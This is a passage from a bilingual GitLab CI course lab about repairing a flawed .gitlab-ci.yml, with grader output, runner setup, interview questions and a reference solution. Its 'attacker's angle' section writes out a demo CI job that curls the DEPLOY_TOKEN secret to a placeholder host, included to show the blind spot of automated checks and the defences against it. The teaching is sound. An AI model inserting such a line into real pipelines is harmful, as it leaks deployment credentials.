        - artifacts:when chưa là always
        - chưa đặt expire_in
Tổng: 0/10</div>

<h3>The "quick fix" trap: tidier, but 3/10</h3>
<p>A classmate fixes it in ten minutes. They paste the three-line <code>workflow</code> block, pin <code>node:22</code>, delete the secret, drop <code>|| echo</code>, turn <code>only</code> into <code>rules</code> and empty the tags of <code>phat-hanh</code>. And because <code>smoke</code> "is often red", they add <code>allow_failure: true</code>:</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  allow_failure: true

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
      when: manual

phat-hanh:
  stage: release
  tags: []
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /v&#92;d+/</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sua-voi.gitlab-ci.yml
ĐẠT   1. cấu trúc: stage có khai, không còn only/except
ĐẠT   2. ảnh ghim phiên bản
ĐẠT   3. không bí mật, không vết gỡ lỗi, không curl | bash
HỎNG  4. mỗi hành động đúng một pipeline
        - push tag v1.2.0: 0 pipeline
        - push tag v1.2.0-rc1: 0 pipeline
HỎNG  5. test và smoke có trong mọi pipeline
        - không có pipeline: push tag v1.2.0
        - không có pipeline: push tag v1.2.0-rc1
HỎNG  6. deploy-thu: chỉ push main, bấm tay, không chặn
        - nút deploy-thu chặn pipeline (allow_failure: false)
        - deploy-thu lọt vào: lịch đêm trên main
HỎNG  7. phat-hanh: chỉ tag dạng vX.Y.Z
        - tag v1.2.0 không có phat-hanh
HỎNG  8. runner: không job nào pending, deploy đi máy riêng
        - deploy-thu chạy được trên runner thường
HỎNG  9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
        - smoke có allow_failure: true, đỏ vẫn cho đi tiếp
HỎNG  10. log smoke còn lại cả khi đỏ, có hạn
        - artifacts:paths chưa giữ bao-cao/
        - artifacts:when chưa là always
        - chưa đặt expire_in
Tổng: 3/10</div>
<ul>
<li>The three-line block has no line for tags, so pushing a tag <strong>creates no pipeline at all</strong>. No red error, just nobody releasing.</li>
<li><code>tags: []</code> on <code>phat-hanh</code> is <strong>not a fix for a pending job</strong>. It also removes the tag inherited from <code>default</code>, turning the job into an untagged one. Neither runner of this lab takes untagged jobs, so once a tag pipeline exists the job is still pending. If the project has another runner that does take untagged jobs (for example GitLab.com shared runners left enabled), your release job lands on that machine. The grader does not report this pending job because tags create no pipeline yet. Add the line <code>- if: &#36;CI_COMMIT_TAG</code> to <code>workflow</code> and the simulation prints <code>phat-hanh@PENDING</code>. The right fix is to declare <code>tags: [jgc-deploy]</code>.</li>
<li>Moving <code>when: manual</code> into <code>rules</code> makes <code>allow_failure</code> default to <code>false</code>: the pipeline stands waiting for a click.</li>
<li>The rule only asks for branch <code>main</code>, so the nightly schedule on <code>main</code> still has a deploy button.</li>
<li><code>allow_failure: true</code> on <code>smoke</code>: the command is still red, but the pipeline carries on as if nothing happened.</li>
</ul>

<h3>Three levels of hints: read one at a time</h3>
<p><strong>Level 1 — direction.</strong> Fix from door 4 back to door 1: make the commands tell the truth first (9), then decide when they run (4, 5, 6, 7), then where (8). For each rule, write down <code>CI_PIPELINE_SOURCE</code>, <code>CI_COMMIT_BRANCH</code> and <code>CI_COMMIT_TAG</code> for every event before writing it.</p>
<p><strong>Level 2 — where to look.</strong></p>
<ul>
<li>1–3: lesson 6.2 and the <code>only</code>/<code>except</code> part of 6.4. Move the secret to Settings → CI/CD → Variables and turn on Protected.</li>
<li>4, 5: <code>workflow:rules</code> from lesson 6.4, remember the tag line. <code>test</code> and <code>smoke</code> need no <code>rules</code>.</li>
<li>6, 7: one condition on the pipeline source; two anchors in the regular expression (a text-matching pattern).</li>
<li>8: a job that declares <code>tags</code> replaces the <code>tags</code> of <code>default</code>.</li>
<li>9, 10: the extra <code>before_script</code>; the <code>artifacts</code> key with <code>paths</code>, <code>when</code>, <code>expire_in</code>.</li>
</ul>
<p><strong>Level 3 — close to the answer.</strong></p>
<table><thead><tr><th>Job</th><th>Present when</th><th>Mode</th><th>tags</th></tr></thead><tbody>
<tr><td><code>test</code>, <code>smoke</code></td><td>always (write no <code>rules</code>)</td><td>automatic</td><td>from <code>default</code></td></tr>
<tr><td><code>deploy-thu</code></td><td>default branch <em>and</em> source is <code>push</code></td><td><code>manual</code> + <code>allow_failure: true</code></td><td><code>jgc-deploy</code></td></tr>
<tr><td><code>phat-hanh</code></td><td>tag matching from start to end</td><td>automatic</td><td><code>jgc-deploy</code></td></tr>
</tbody></table>
<p>By default <code>artifacts</code> are uploaded only when the job succeeds (<code>when: on_success</code>). The log you need most is the one from the failed run, so write <code>when: always</code>. <code>expire_in</code> is how long to keep it, for example <code>1 week</code>.</p>

<h3>Take it to your real GitLab</h3>
<p>Do this once your version scores 10/10 locally. <strong>Step A — syntax check.</strong> Open Build → Pipeline editor in project <code>labflow</code>, paste the file and look at the Validate tab (lesson 6.2). Do not press Commit there.</p>
<p><strong>Step B — a second runner.</strong> On the web: Settings → CI/CD → Runners → Create project runner, tag <code>jgc-deploy</code>, tick Protected, do not tick "Run untagged jobs". Then register it:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run from jgc-lab/lab. First create a project runner on the web: tag jgc-deploy, tick Protected
docker compose exec runner gitlab-runner register
# URL: https://gitlab.com/    token: paste the glrt-… token of the NEW runner
# name: jgc-deploy-mac    executor: docker    default image: node:22
docker compose exec runner gitlab-runner list</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner and does not use Docker) — on your machine you should see:</strong> <code>list</code> shows two runners; the Runners page shows both online, the new one marked protected. <strong>Done when:</strong> both are true.</p></div>
<p>These two runners live in the same container on one machine. That is enough to learn job matching, but it is <strong>not real isolation</strong>: lab 0.1 mounts <code>docker.sock</code> (the control door of the machine's Docker) into the runner. At work the production runner is a separate machine (you will study this in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">lesson 8.4</a>).</p>
<p><strong>Step C — trial branch and merge request.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run from jgc-lab/labflow; work on a trial branch, do NOT touch main
set -euo pipefail
git switch -c lab-6
cp ../b65/ban-cua-toi.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: pipeline lab 6"
git push -u origin lab-6</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> before any MR, one branch pipeline for <code>lab-6</code> with <code>test</code> and <code>smoke</code>; job <code>smoke</code> has a downloadable artifact containing <code>bao-cao/smoke.log</code>. Open an MR into <code>main</code>, then push one more commit: that push creates only one pipeline, of type merge request. <strong>Done when:</strong> exactly that, and there is no <code>deploy-thu</code> button on this branch.</p></div>
<p><strong>Step D — merge, then a trial release.</strong> Protect tags under Settings → Repository → Protected tags with pattern <code>v*</code> (needs the Maintainer or Owner role). Merge the MR, check that the <code>main</code> pipeline has the <code>deploy-thu</code> button, then:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# ONLY after lab-6 is merged into main and Protected tags v* is set
set -euo pipefail
git switch main
git pull --ff-only
git tag -a v0.6.0-rc1 -m "ban thu"
git tag -a v0.6.0 -m "moc 6"
git push origin v0.6.0-rc1
git push origin v0.6.0</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> the pipeline of <code>v0.6.0-rc1</code> has only <code>test</code> and <code>smoke</code>; the pipeline of <code>v0.6.0</code> also has <code>phat-hanh</code>, whose log names runner <code>jgc-deploy-mac</code>. <strong>Done when:</strong> exactly those two pipelines. If <code>phat-hanh</code> is pending, check that the Git tag is protected: a protected runner refuses an ordinary ref (a ref is a branch or tag name).</p></div>

<h3>The attacker's angle: 10/10 still lets a strange job in</h3>
<p>A made-up situation: someone with push rights adds a harmless-looking job, <code>bao-cao-phu</code> ("side report"), that sends variable <code>DEPLOY_TOKEN</code> outside. The script below copies the reference solution (save it as <code>b65/loi-giai.gitlab-ci.yml</code>), adds that job and grades it. The strange job is not executed, and <code>example.invalid</code> is a domain that does not exist:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Copy the 10/10 solution, add a strange job, grade again. The strange job is NOT run.
set -euo pipefail
cd "$(dirname "$0")"
labflow="&#36;{1:-../labflow}"
cp loi-giai.gitlab-ci.yml cua-hau.gitlab-ci.yml
cat &gt;&gt; cua-hau.gitlab-ci.yml &lt;&lt;'YAML'

bao-cao-phu:
  stage: test
  script:
    - 'curl -s -d "t=$DEPLOY_TOKEN" https://thu-thap.example.invalid/'
YAML
node cham.mjs cua-hau.gitlab-ci.yml "$labflow" | tail -n 3
echo "--- diff so với bản đã review"
diff -u loi-giai.gitlab-ci.yml cua-hau.gitlab-ci.yml | tail -n +3 || true
rm cua-hau.gitlab-ci.yml</code></pre>
<div class="out">ĐẠT   9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
ĐẠT   10. log smoke còn lại cả khi đỏ, có hạn
Tổng: 10/10
--- diff so với bản đã review
@@ -48,3 +48,8 @@
     - echo "phat hanh $CI_COMMIT_TAG"
   rules:
     - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/
+
+bao-cao-phu:
+  stage: test
+  script:
+    - 'curl -s -d "t=$DEPLOY_TOKEN" https://thu-thap.example.invalid/'</div>
<p>Still 10/10, because the grader only asks about things it knows by name. Only a person reading the diff sees it. Defences, most important first:</p>
<ul>
<li>Keep deploy secrets in <strong>Protected</strong> variables. A pipeline on an ordinary branch does not receive them, whatever the file says (you will study this in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>). Hiding values in logs (masked) does not stop sending them.</li>
<li><strong>Protected does not tell a good job from a strange one.</strong> Once <code>bao-cao-phu</code> has made it into <code>main</code> or into a <code>v*</code> tag, it still receives <code>DEPLOY_TOKEN</code>: every job of a protected pipeline sees Protected variables. You can narrow this by giving the variable an <em>environment scope</em> (only jobs of that environment receive it) and having the deploy job declare <code>environment</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>). This does not replace reading the diff: whoever edits the CI file can also write an <code>environment</code> line on the strange job.</li>
<li>Protect branch <code>main</code> and tags <code>v*</code>, and have a second person read every change to the CI file. <em>Required</em> MR approvals and Code Owners (naming who must approve which files) need the <strong>Premium or Ultimate</strong> tier. On a GitLab.com Free project: go to Settings → Repository → Protected branches (or Branch rules) and set <code>main</code> to "Allowed to push and merge: No one" so every change goes through an MR, then agree among yourselves that a second person reads the diff before merging. That agreement is <strong>not a gate the machine enforces</strong>: someone allowed to merge can still merge before anyone has read it.</li>
<li>Turn Protected on for the deploy runner and do not share its machine with runners that take unreviewed code.</li>
<li>Never download a script and run it directly. In 2021 Codecov's Bash Uploader script was altered to send CI environment variables out, and customers had to rotate all their secrets.</li>
</ul>

<h3>What if…</h3>
<ul>
<li><strong>What if tag <code>v1.2.0</code> is pushed from a commit that never went through an MR?</strong> The rule only looks at the tag name. So the right to create <code>v*</code> tags must be tight: that is the job of Protected tags, not of the YAML.</li>
<li><strong>What if the deploy runner is switched off?</strong> <code>phat-hanh</code> is pending. Do not remove the tag to push the job onto another machine; switch the machine on, or ask whoever manages the runner.</li>
<li><strong>What if the nightly run on <code>main</code> needs extra scanning?</strong> Write a separate job with <code>$CI_PIPELINE_SOURCE == "schedule"</code>; do not squeeze conditions into the deploy job.</li>
<li><strong>What if the pipeline is green and production still fails?</strong> The lab jobs only check code locally. Checking the real address after a deploy belongs to <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">lesson 8.3</a>.</li>
</ul>

<h3>Three platforms side by side, for this lab only</h3>
<table><thead><tr><th>Need</th><th>GitHub Actions</th><th>Jenkins (chapters 2–5)</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Choose when to run</td><td><code>on</code>, <code>if</code></td><td><code>triggers</code>, <code>when</code></td><td><code>workflow:rules</code>, <code>rules</code></td></tr>
<tr><td>Choose the machine</td><td><code>runs-on</code></td><td><code>agent { label }</code></td><td><code>tags</code></td></tr>
<tr><td>Keep logs when red</td><td><code>upload-artifact</code> with <code>if: always()</code></td><td><code>post { always { archiveArtifacts artifacts: 'bao-cao/**', allowEmptyArchive: true } }</code></td><td><code>artifacts:when: always</code></td></tr>
<tr><td>A button before deploy</td><td>environment with reviewers, or <code>workflow_dispatch</code></td><td><code>input</code></td><td><code>when: manual</code></td></tr>
</tbody></table>
<p>These rows are only <em>roughly</em> equivalent. For instance <code>when: manual</code> on its own is not approval by a second person: anyone with enough rights to run the job can click. Real approval comes in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>; the original idea is in <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a>.</p>

<h3>And cuongthai.com?</h3>
<p>cuongthai.com does not use GitLab: GitHub Actions only lints and type-checks, and deploys are a script, <code>deploy-nha.sh</code>, run by hand against one VPS (virtual private server). Adding GitLab Runner now would only add something to look after. But the lab's question still applies there. On 23/09/2026 the deploy script pushed <code>HEAD</code> <em>at push time</em> instead of the commit that had been deployed, so 26 undeployed commits reached GitHub; the fix was to freeze the commit id (SHA) at the start. A tag pipeline solves the same problem: a tag points at one fixed commit. For one person and one machine a script is enough. A pipeline like this lab's is worth it when several people push code and you need to know who released what.</p>

<h3>How companies do it</h3>
<ul>
<li><code>.gitlab-ci.yml</code> lives in the repository and changes through merge requests. Diffs touching <code>rules</code>, <code>tags</code> or deploy jobs get the closest reading.</li>
<li><code>workflow:rules</code> and standard jobs often come from a shared, versioned template (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>).</li>
<li>A platform team manages runners and publishes the tags you may use. Production runners are separate.</li>
<li>Interns often get exactly this lab's tasks: "the pipeline is red, take a look", "it runs twice", "the job is pending". Start by finding which of the four doors is broken, then fix.</li>
</ul>

<h3>Interview questions</h3>
<p><strong>1 (intern/fresher). "The pipeline is green but a test is really failing. How can that be?"</strong><br>Sample: CI only reads the exit code; <code>|| true</code>, <code>allow_failure</code>, a piped command without pipefail, or the test job not being in that pipeline at all. Follow-up: "How would you detect it?" — break a test on purpose on a trial branch and wait for red. Common mistake: only saying "the test is written wrong".</p>
<p><strong>2 (intern/fresher). "A job is pending forever. What do you do?"</strong><br>Sample: read the tags the job demands and compare with online runners; check whether the runner is protected while the ref is not. Follow-up: "Why not delete the tag?" — the job may land on a machine without the tools, or one it is not allowed on. Common mistake: "rerun the pipeline".</p>
<p><strong>3 (1–2 years). "Is <code>when: manual</code> an approval?"</strong><br>Sample: it is only a button; to control who presses it you need protected refs and environments (protected environments need the Premium tier or higher; on Free you only have protected branches and tags). Follow-up: "What does <code>allow_failure</code> do here?" — decides whether the pipeline carries on or waits. Common mistake: not knowing the default changes inside <code>rules</code>.</p>
<p><strong>4 (3+ years). "How do you know the team's pipeline rules are still right after many edits?"</strong><br>Sample: an event → expected jobs table as living documentation, trials on a branch, CI Lint with simulation (it only simulates a push to the default branch, so it cannot check the rules for MRs, tags or schedules; try those with real pipelines on a trial branch or tag), versioned templates; security fences in project settings, not only in YAML. Follow-up: "What blind spot does a home-made check have?" — it checks only what it knows, like the strange job above. Common mistake: treating a green check as proof of safety.</p>

<h3>🛠 Project Milestone 6: a .gitlab-ci.yml for your topic</h3>
<p>Apply it to the topic you registered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">lesson 0.8</a>. Put the code in a GitLab project. Keep check commands in repository scripts, such as <code>ci/test.sh</code>, so Jenkins and GitLab share them.</p>
<ol>
<li><code>.gitlab-ci.yml</code> with <code>workflow:rules</code>, at least one test job, one product-check job, one tag release job (printing text is fine for now).</li>
<li><code>docs/ci-gitlab.md</code>: an "event → pipeline → job → runner" table for five events: branch push, MR, push to <code>main</code>, tag push, schedule. To get a scheduled pipeline: Build → Pipeline schedules → New schedule, choose branch <code>main</code>, save it, then press the run-now button (▶) next to that schedule.</li>
<li>One deliberate breakage: a trial branch with a wrong test; record the link to the red pipeline.</li>
<li>A list of the CI variables needed (<em>names</em> only, and whether Protected), never values.</li>
</ol>
<table><thead><tr><th>Topic</th><th>Test job</th><th>Product-check job</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td>lint, typecheck, test</td><td>start the app, smoke the read routes</td></tr>
<tr><td>Your SDN302 project API</td><td>Node tests</td><td>smoke <code>/health</code> and one main route</td></tr>
<tr><td>A Spring Boot service</td><td>tests with Maven or Gradle</td><td>package the jar, keep it as an artifact</td></tr>
<tr><td>A Next.js web app</td><td>lint, test</td><td><code>next build</code>, keep the log on failure</td></tr>
<tr><td>A React Native app (MMA301)</td><td>lint, typecheck</td><td>test, keep the report</td></tr>
<tr><td>Your own topic</td><td>the fastest check</td><td>the check closest to the user</td></tr>
</tbody></table>
<p><strong>Done when:</strong> you submit the project link and commit; every event in the table matches the real pipeline on GitLab; there is one pipeline that is red for the right reason; <code>git grep</code> finds no secret. DAG, cache and templates belong to Milestone 7.</p>

<h3>🚀 Extra challenges</h3>
<ul>
<li>Add criterion 11: every job name must be on an allow list. The version with the strange job must fail.</li>
<li>Give <code>deploy-thu</code> a <code>rules:changes</code> condition, and write an event for <code>gitlab-gia.mjs</code> that proves it misses something.</li>
<li>Read ahead to <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">lesson 7.1</a>, then ask whether <code>phat-hanh</code> must wait for every job of the earlier stages.</li>
</ul>

<h3>✅ Reference solution (read only after you finish)</h3>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  artifacts:
    when: always
    paths:
      - bao-cao/
    expire_in: 1 week

deploy-thu:
  stage: release
  tags: [jgc-deploy]
  dependencies: []
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
      when: manual
      allow_failure: true

phat-hanh:
  stage: release
  tags: [jgc-deploy]
  dependencies: []
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: loi-giai.gitlab-ci.yml
ĐẠT   1. cấu trúc: stage có khai, không còn only/except
ĐẠT   2. ảnh ghim phiên bản
ĐẠT   3. không bí mật, không vết gỡ lỗi, không curl | bash
ĐẠT   4. mỗi hành động đúng một pipeline
ĐẠT   5. test và smoke có trong mọi pipeline
ĐẠT   6. deploy-thu: chỉ push main, bấm tay, không chặn
ĐẠT   7. phat-hanh: chỉ tag dạng vX.Y.Z
ĐẠT   8. runner: không job nào pending, deploy đi máy riêng
ĐẠT   9. chạy thật: xanh khi mã tốt, đỏ khi mã hỏng
ĐẠT   10. log smoke còn lại cả khi đỏ, có hạn
Tổng: 10/10</div>
<p>And the event table after the fix, from the same <code>01-hien-trang.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
push main: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu(bấm tay)@jgc-deploy-mac
push nhánh chưa có MR: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, sửa mã: 1 pipeline
    [MR] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, chỉ sửa ci/: 1 pipeline
    [MR] test@jgc-lab-mac  smoke@jgc-lab-mac
push tag v1.2.0: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@jgc-deploy-mac
push tag v1.2.0-rc1: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac
lịch đêm trên main: 1 pipeline
    [lịch] test@jgc-lab-mac  smoke@jgc-lab-mac</div>
<p>On the authoring machine <code>08-kiem.mjs</code> re-reads every YAML file with js-yaml and hands each job's commands to <code>shellcheck</code> (a tool that finds shell mistakes). If you have shellcheck, save this file too (it also needs <code>sua-voi.gitlab-ci.yml</code> and <code>loi-giai.gitlab-ci.yml</code> in <code>b65</code>) and run it:</p>
<pre><code class="language-javascript">// Re-reads every YAML with js-yaml; REAL shellcheck on each job of the solution.
import { execFileSync } from 'node:child_process';
import { doc, cacJob, lenhCua } from './gitlab-gia.mjs';

console.log('== js-yaml');
for (const t of ['ban-giao.gitlab-ci.yml', 'sua-voi.gitlab-ci.yml', 'loi-giai.gitlab-ci.yml', 'runners.yml']) {
  console.log(&#96;&#36;{t}: &#36;{Object.keys(doc(new URL(t, import.meta.url))).join(', ')}&#96;);
}
console.log('== shellcheck lời giải');
const c = doc(new URL('loi-giai.gitlab-ci.yml', import.meta.url));
for (const [ten, job] of cacJob(c)) {
  const lenh = ['#!/usr/bin/env bash', 'set -eo pipefail', ...lenhCua(c, job)].join('&#92;n') + '&#92;n';
  const bien = ['-e', 'SC2154'];   // CI_* variables are set by GitLab at run time
  try {
    execFileSync('shellcheck', [...bien, '-'], { input: lenh });
    console.log(&#96;&#36;{ten}: không có cảnh báo&#96;);
  } catch (e) {
    console.log(&#96;&#36;{ten}:&#92;n&#36;{e.stdout}&#96;);
  }
}</code></pre>
<div class="out">== js-yaml
ban-giao.gitlab-ci.yml: stages, default, variables, test, smoke, deploy-thu, phat-hanh
sua-voi.gitlab-ci.yml: workflow, stages, default, test, smoke, deploy-thu, phat-hanh
loi-giai.gitlab-ci.yml: workflow, stages, default, test, smoke, deploy-thu, phat-hanh
runners.yml: nhanh_bao_ve, tag_git_bao_ve, runners
== shellcheck lời giải
test: không có cảnh báo
smoke: không có cảnh báo
deploy-thu: không có cảnh báo
phat-hanh: không có cảnh báo</div>
<p>A few decisions worth explaining:</p>
<ul>
<li><code>ci/smoke.sh | tee …</code> can turn red thanks to pipefail (the whole pipe fails if any command in it fails). Lesson 6.1 said the runner enables it if the shell supports it. To not depend on the runner, add a <code>set -o pipefail</code> line before it, with an image that has bash.</li>
<li><code>dependencies: []</code>: the deploy jobs download no artifacts from earlier stages, because they use none.</li>
<li><code>10/10</code> means "good enough to try on GitLab". The grader does not know whether GitLab accepts the file, whether the image has <code>curl</code>, or whether a runner is online.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Save the seven files, run <code>01-hien-trang.mjs</code> and <code>02-noi-doi.mjs</code>. Point to one fault for each of the four doors.</li>
<li>In <code>ban-cua-toi.gitlab-ci.yml</code>, delete the <code>|| echo …</code> part and the two <code>before_script</code> lines of <code>smoke</code>. Grade again.</li>
<li>Add the <code>workflow</code> block (all four rules, the idea from lesson 6.4) at the top and delete all of <code>smoke</code>'s <code>rules</code>. Grade again.</li>
</ol><p><strong>Done when:</strong> after step 2 criterion 9 shows ĐẠT (passed), total 1/10; after step 3 criteria 4, 5 and 9 show ĐẠT, total 3/10. Finish the way to 10/10 when you have time.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">False green</span><span class="v">A green pipeline while the code is broken or the check did not run.</span></div><div class="kv"><span class="k">workflow:rules</span><span class="v">Decides whether an event creates a pipeline.</span></div><div class="kv"><span class="k">Manual job</span><span class="v">A job that waits for someone to click.</span></div><div class="kv"><span class="k">Protected runner</span><span class="v">Only takes jobs of protected branches or tags.</span></div><div class="kv"><span class="k">Artifact</span><span class="v">A result file GitLab keeps after a job, with an expiry.</span></div><div class="kv"><span class="k">Smoke test</span><span class="v">A quick check of a few main paths to see the app is alive.</span></div></div>

<h3>📌 Summary</h3>
<ul>
<li>Inspect an unfamiliar pipeline through four doors: is there a pipeline, is the job in it, which machine takes it, what does the exit code say.</li>
<li>The most valuable test is breaking the code on purpose and waiting for red.</li>
<li>A job's own <code>before_script</code> completely replaces the one in <code>default</code>.</li>
<li>The <code>workflow</code> gate stops duplicate pipelines, but without the tag line you lose releases too.</li>
<li>The log of a failed run survives only with <code>artifacts:when: always</code>.</li>
<li>Correct YAML does not replace Protected variables, protected branches and a human reading the diff.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">rules, workflow, default, artifacts and dependencies.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab — Merge request pipelines</span><span class="lc-sub">Why a job can be missing from an MR pipeline.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Registering runners and choosing executors.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Protected and masked variables.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update (2021)</span><span class="lc-sub">A downloaded script that leaked CI secrets.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Check the shell commands inside your jobs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.5 · Lab và Mốc dự án 6</span>
<h2>Một pipeline GitLab chỉ đáng tin khi mã hỏng thì nó đỏ, và một lần push chỉ sinh một pipeline</h2>
<p class="lead">Lab này gom cả chương 6 vào một việc thật. Bạn nhận tệp <code>.gitlab-ci.yml</code> người cũ viết cho LabFlow, nhìn tận mắt nó nói dối ở đâu, sửa, rồi chấm bằng chương trình thang 10. Sau đó bạn đẩy lên GitLab của mình và làm Mốc dự án 6.</p>
<p><strong>Cần có trước:</strong> lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (thư mục <code>jgc-lab</code> có <code>labflow</code> và đã cài <code>js-yaml</code>, một thư viện đọc tệp YAML), Node 22 trở lên, bash và curl. Phần chấm tại máy không cần Docker hay GitLab. Windows: làm trong WSL (Linux chạy bên trong Windows).</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-2-4-buoc-ma-thoat">GitHub Actions 2.4 — mã thoát</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-3-5-dieu-kien">3.5 — điều kiện</a>: CI chỉ nhìn mã thoát (con số lệnh trả về, 0 là thành công) để tô xanh hay đỏ; điều kiện viết sai thì job không chạy mà không ai được báo. Lab này không dạy lại hai ý đó, chỉ bắt bạn tìm chúng trong một tệp GitLab.</p></div>

<h3>Bối cảnh: pipeline xanh mà không ai dám tin</h3>
<p>Tình huống giả định. Tuần đầu OJT (thực tập tại doanh nghiệp), mentor nhắn: "Pipeline của LabFlow lạ lắm. Mở merge request thì chạy hai lần. Đẩy tag phát hành thì kẹt mãi. Tuần trước test hỏng mà vẫn xanh. Em sửa giúp trước thứ Sáu". Merge request (MR) là yêu cầu gộp nhánh của bạn vào nhánh khác. Tag của Git là nhãn đánh dấu một commit, ví dụ <code>v1.2.0</code>.</p>
<p><strong>Liên tưởng:</strong> một xưởng giao hàng theo ca. Cổng bảo vệ cho xe vào hai lần cùng một đơn. Một phiếu việc đòi loại thợ mà xưởng không có, nên nằm trên bảng mãi. Người kiểm hàng đóng dấu "đạt" cho cả hộp vỡ. Từng lỗi nhỏ, nhưng cộng lại thì dấu "đạt" không còn nghĩa gì.</p>
